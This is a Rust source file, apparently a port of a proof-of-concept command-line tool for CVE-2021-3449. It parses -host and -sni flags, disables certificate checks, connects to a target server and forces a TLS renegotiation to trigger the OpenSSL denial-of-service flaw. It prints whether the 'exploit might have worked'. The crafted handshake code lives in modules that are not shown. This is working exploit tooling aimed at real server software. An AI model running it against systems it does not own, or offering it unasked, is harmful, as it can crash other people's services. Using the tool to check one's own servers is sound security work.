// Ported from: the CLI — the CVE-2021-3449 PoC CLI, with a hand-rolled
// re-implementation of the original `flag` package semantics for the two flags used.
#![allow(dead_code)]

mod alert;
mod auth;
mod cipher_suites;
mod common;
mod conn;
mod errors;
mod handshake_client;
mod handshake_messages;
mod key_agreement;
mod key_schedule;
mod prf;
#[cfg(test)]
mod sigtest;
#[cfg(test)]
mod pss_test;
mod tls;
mod x509;

use common::{Config, RenegotiationSupport};

const FLAG_HOST_USAGE: &str = "host:port to connect to";
const FLAG_SNI_USAGE: &str = "servername";

/// Ported from: the original flag package output for this program.
fn usage(program: &str) -> String {
    format!(
        "Usage of {}:\n  -host string\n    \t{}\n  -sni string\n    \t{}\n",
        program, FLAG_HOST_USAGE, FLAG_SNI_USAGE
    )
}

/// Ported from: the original flag.ExitOnError parsing for flag.String("host"/"sni").
/// Accepts -flag value, -flag=value, --flag value, --flag=value; stops at the
/// first non-flag argument. On error: print message + usage to stderr, exit 2.
/// On -h/--help: print usage to stderr, exit 0 (observed the original behavior).
fn parse_flags(args: &[String]) -> Result<(String, String), i32> {
    let program = args.first().cloned().unwrap_or_default();
    let usage = usage(&program);
    let mut host: Option<String> = None;
    let mut sni: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        let arg = &args[i];
        if !arg.starts_with('-') || arg == "-" {
            // the original flag parsing stops at the first non-flag argument.
            break;
        }
        let (name, inline_value): (String, Option<String>) = {
            let stripped = arg.trim_start_matches('-');
            match stripped.find('=') {
                Some(eq) => (stripped[..eq].to_string(), Some(stripped[eq + 1..].to_string())),
                None => (stripped.to_string(), None),
            }
        };
        match name.as_str() {
            "host" | "sni" => {
                let value = match inline_value {
                    Some(v) => v,
                    None => {
                        i += 1;
                        match args.get(i) {
                            Some(v) => v.clone(),
                            None => {
                                eprint!("flag needs an argument: -{}\n{}", name, usage);
                                return Err(2);
                            }
                        }
                    }
                };
                if name == "host" {
                    host = Some(value);
                } else {
                    sni = Some(value);
                }
            }
            "h" | "help" => {
                eprint!("{}", usage);
                return Err(0);
            }
            _ => {
                eprint!("flag provided but not defined: -{}\n{}", name, usage);
                return Err(2);
            }
        }
        i += 1;
    }
    Ok((host.unwrap_or_default(), sni.unwrap_or_default()))
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let (host, servername) = match parse_flags(&args) {
        Ok(v) => v,
        Err(code) => std::process::exit(code),
    };

    // Ported from: the CLI
    let config = Config {
        insecure_skip_verify: true,
        renegotiation: RenegotiationSupport::RenegotiateFreelyAsClient,
        server_name: servername,
        ..Default::default()
    };

    // Connect to the target, forcing TLSv1.2
    let mut conn = match tls::tls_dial(&host, &config) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("failed to connect: {}", e);
            std::process::exit(1);
        }
    };
    eprintln!("connected");

    // Force a TLS renegotiation per RFC 5746.
    match tls::handshake(&mut conn) {
        Err(e) if e.to_string() == "tls: handshake failure" => {
            eprintln!("server is not vulnerable, exploit failed")
        }
        Err(e) => {
            eprintln!("malicious handshake failed, exploit might have worked: {}", e)
        }
        Ok(()) => {
            eprintln!("malicious renegotiation successful, exploit failed")
        }
    }
}
